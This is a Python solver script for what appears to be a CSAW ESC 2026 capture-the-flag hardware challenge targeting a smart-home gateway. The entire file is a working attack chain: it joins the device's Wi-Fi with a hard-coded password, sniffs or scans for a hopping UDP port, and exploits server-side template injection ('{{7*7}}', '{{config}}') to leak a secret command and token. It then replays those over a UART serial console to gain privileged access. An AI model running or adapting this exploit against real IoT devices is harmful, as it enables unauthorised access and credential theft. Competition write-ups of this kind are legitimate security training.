#!/usr/bin/env python
# to get flag: run sudo python solver -serial /dev/ttyUSB0

# sudo python solve.py --iface wlan0 --serial /dev/ttyUSB0
# sudo python solve.py --iface wlan0 --serial /dev/ttyUSB0 --wifi
# sudo python solve.py --iface wlan0 --no-pivot


import argparse, json, os, re, select, socket, struct, subprocess, sys, time

FLAG_RE = re.compile(rb"[A-Za-z0-9_]+\{[^}\r\n]+\}")
ETH_P_IP = 0x0800
ETH_P_ALL = 0x0003


def log(stage, msg):
    print(f"[{stage:^9}] {msg}", flush=True)


# raw packet sniffer (receives below the firewall)
class Sniffer:
    def __init__(self, iface, host):
        self.host = host
        self.s = socket.socket(
            socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL)
        )
        self.s.bind((iface, 0))
        self.s.setblocking(False)

    def collect(self, dport=None, broadcast=False, timeout=3.0):
        deadline = time.time() + timeout
        while time.time() < deadline:
            r, _, _ = select.select([self.s], [], [], 0.3)
            if not r:
                continue
            frame = self.s.recv(65535)
            if len(frame) < 14 + 20 + 8:
                continue
            if struct.unpack("!H", frame[12:14])[0] != ETH_P_IP:
                continue
            ip = frame[14:]
            ihl = (ip[0] & 0x0F) * 4
            if ip[9] != 17:  # not UDP
                continue
            src = ".".join(map(str, ip[12:16]))
            dst = ".".join(map(str, ip[16:20]))
            if src != self.host:
                continue
            udp = ip[ihl:]
            sport, dstport, ulen = struct.unpack("!HHH", udp[0:6])
            payload = udp[8:ulen] if ulen >= 8 else udp[8:]
            if broadcast and dst.endswith(".255"):
                return payload, sport, dstport
            if dport is not None and dstport == dport:
                return payload, sport, dstport
        return None, None, None

    def close(self):
        self.s.close()


# UDP template-server oracle
class AirwaveOracle:
    def __init__(self, host, base, span, timeout, port, sniffer):
        self.host, self.base, self.span = host, base, span
        self.timeout, self.port, self.sniff = timeout, port, sniffer

    def discover_port(self, wait=8.0):
        if self.sniff:
            payload, _, dport = self.sniff.collect(broadcast=True, timeout=wait)
            if dport:
                self.port = dport
                log("enumerate", f"live door = udp/{dport} (beacon sniff)")
                return dport
            raise RuntimeError("no beacon seen; check --iface / rejoin AP")
        return self._active_scan()  # no-sniff fallback

    def _active_scan(self, probe=b"{{7*7}}", wait=3.0):
        lo, hi = self.base - self.span, self.base + self.span
        socks = {}
        for p in range(lo, hi + 1):
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.setblocking(False)
            try:
                s.bind(("", 0))
                s.sendto(probe, (self.host, p))
                socks[s.fileno()] = (s, p)
            except OSError:
                s.close()
        try:
            deadline = time.time() + wait
            while time.time() < deadline:
                r, _, _ = select.select([s for s, _ in socks.values()], [], [], 0.3)
                for s in r:
                    try:
                        data, src = s.recvfrom(4096)
                    except OSError:
                        continue
                    if src[0] == self.host and b"status_update" not in data:
                        self.port = socks[s.fileno()][1]
                        log("enumerate", f"live door = udp/{self.port} (active scan)")
                        return self.port
        finally:
            for s, _ in socks.values():
                s.close()
        raise RuntimeError(
            "no door answering; open the firewall or run with sudo (raw sniff)"
        )

    def render(self, expr, retries=4):
        if self.port is None:
            self.discover_port()
        payload = expr.encode() if isinstance(expr, str) else expr
        for _ in range(retries):
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.bind(("", 0))
            lport = s.getsockname()[1]
            s.settimeout(self.timeout)
            try:
                s.sendto(payload, (self.host, self.port))
                if self.sniff:
                    data, _, _ = self.sniff.collect(dport=lport, timeout=self.timeout)
                    if data is not None and b"Wrong Door" not in data:
                        return data
                else:
                    while True:
                        data, src = s.recvfrom(4096)
                        if src[0] != self.host or b"status_update" in data:
                            continue
                        if b"Wrong Door" in data:
                            break
                        return data
            except socket.timeout:
                pass
            finally:
                s.close()
            self.discover_port()  # re-aim (port hopped) and retry
        raise RuntimeError(f"no answer for {expr!r} after {retries} tries")


# UART privileged-CLI pivot
class UartPivot:
    def __init__(self, dev, baud=115200, read_s=3.0):
        import serial

        self.ser = serial.Serial(
            dev, baud, bytesize=8, parity="N", stopbits=1, timeout=0.5
        )
        self.read_s = read_s
        time.sleep(0.3)
        self.ser.reset_input_buffer()

    def _send_read(self, line):
        self.ser.write((line + "\n").encode())
        buf, deadline = b"", time.time() + self.read_s
        while time.time() < deadline:
            chunk = self.ser.readline()
            if chunk:
                buf += chunk
                if FLAG_RE.search(buf):
                    break
        return buf

    def privileged(self, cmd, token):
        for line in (json.dumps({"cmd": cmd, "token": token}), f"{cmd} {token}"):
            out = self._send_read(line)
            m = FLAG_RE.search(out)
            if m:
                return m.group().decode(), out.decode("latin1", "replace")
        return None, out.decode("latin1", "replace")

    def close(self):
        self.ser.close()


# wifi (linux/networkmanager)
def wifi_join(ssid, password, prefix="SmartHomeGW_"):
    if not ssid:
        subprocess.run(["nmcli", "dev", "wifi", "rescan"], capture_output=True)
        time.sleep(3)
        out = subprocess.run(
            ["nmcli", "-t", "-f", "SSID", "dev", "wifi"], capture_output=True, text=True
        ).stdout
        cands = [s for s in out.splitlines() if s.startswith(prefix)]
        if not cands:
            sys.exit(f"[  wifi   ] no '{prefix}*' SSID in scan")
        ssid = cands[0]
    log("wifi", f"joining {ssid}")
    r = subprocess.run(
        ["nmcli", "dev", "wifi", "connect", ssid, "password", password],
        capture_output=True,
        text=True,
    )
    if r.returncode != 0:
        sys.exit(f"[  wifi   ] nmcli failed: {r.stderr.strip() or r.stdout.strip()}")
    time.sleep(2)


def solve(a):
    if a.wifi:
        wifi_join(a.ssid, a.wifi_pass)

    sniffer = None
    if not a.no_sniff:
        if os.geteuid() != 0:
            sys.exit(
                "raw sniff needs root: rerun with sudo, or use --no-sniff (then open the firewall)"
            )
        sniffer = Sniffer(a.iface, a.host)
        log("enumerate", f"raw sniffer up on {a.iface} (firewall-proof receive)")

    oracle = AirwaveOracle(a.host, a.base, a.span, a.timeout, a.port, sniffer)
    try:
        if a.port:  # (1) enumerate
            log("enumerate", f"door pinned to udp/{a.port}")
        else:
            oracle.discover_port()

        probe = oracle.render("{{7*7}}").strip()  # (2) identify
        log(
            "identify",
            "SSTI confirmed: {{7*7}} -> 49"
            if probe == b"49"
            else f"unexpected probe reply {probe!r}",
        )
        variables = [
            v.strip()
            for v in oracle.render("{{config}}").decode("latin1", "replace").split(",")
            if v.strip()
        ]
        log("identify", f"context vars: {variables}")

        secret_var = next(
            (v for v in variables if "secret" in v or "cmd" in v),
            variables[-1] if variables else "secret_cmd",
        )
        leak = (
            oracle.render("{{%s}}" % secret_var).decode("latin1", "replace").strip()
        )  # (3) exploit
        parts = leak.split()
        if not parts:
            sys.exit("[ exploit ] empty leak - re-run (door may have hopped)")
        cmd, token = parts[0], (parts[1] if len(parts) > 1 else "")
        log("exploit", f"{{{{{secret_var}}}}} -> cmd={cmd!r} token={token!r}")
    finally:
        if sniffer:
            sniffer.close()

    if a.no_pivot or not a.serial:
        log("pivot", "skipped; feed the leaked cmd/token to the UART CLI")
        return

    uart = UartPivot(a.serial, a.baud, a.read)  # (4) escalate/pivot
    try:
        flag, transcript = uart.privileged(cmd, token)
    finally:
        uart.close()
    print(
        "---- UART transcript ----\n"
        + transcript.strip()
        + "\n-------------------------"
    )
    if not flag:
        sys.exit("[  pivot  ] no flag in UART output - token may have rotated; re-run")
    log("pivot", f"FLAG: {flag}")
    return flag


def main():
    ap = argparse.ArgumentParser(description="CSAW ESC 2026 Ch3 one-shot solver")
    ap.add_argument("--host", default="192.168.4.1")
    ap.add_argument(
        "--iface", default="wlan0", help="Wi-Fi interface for the raw sniffer"
    )
    ap.add_argument("--base", type=int, default=4210)
    ap.add_argument("--span", type=int, default=16)
    ap.add_argument("--port", type=int, help="pin the UDP door (skip discovery)")
    ap.add_argument("--timeout", type=float, default=3.0)
    ap.add_argument("--serial", help="UART device for the pivot (/dev/ttyUSB0, COM3)")
    ap.add_argument("--baud", type=int, default=115200)
    ap.add_argument("--read", type=float, default=3.0)
    ap.add_argument("--no-pivot", action="store_true", help="stop after the UDP leak")
    ap.add_argument(
        "--no-sniff",
        action="store_true",
        help="use plain UDP recv (needs firewall open)",
    )
    ap.add_argument(
        "--wifi", action="store_true", help="auto-join the SoftAP first (nmcli)"
    )
    ap.add_argument("--ssid")
    ap.add_argument("--wifi-pass", default="gateway-secure-2026")
    solve(ap.parse_args())


if __name__ == "__main__":
    main()
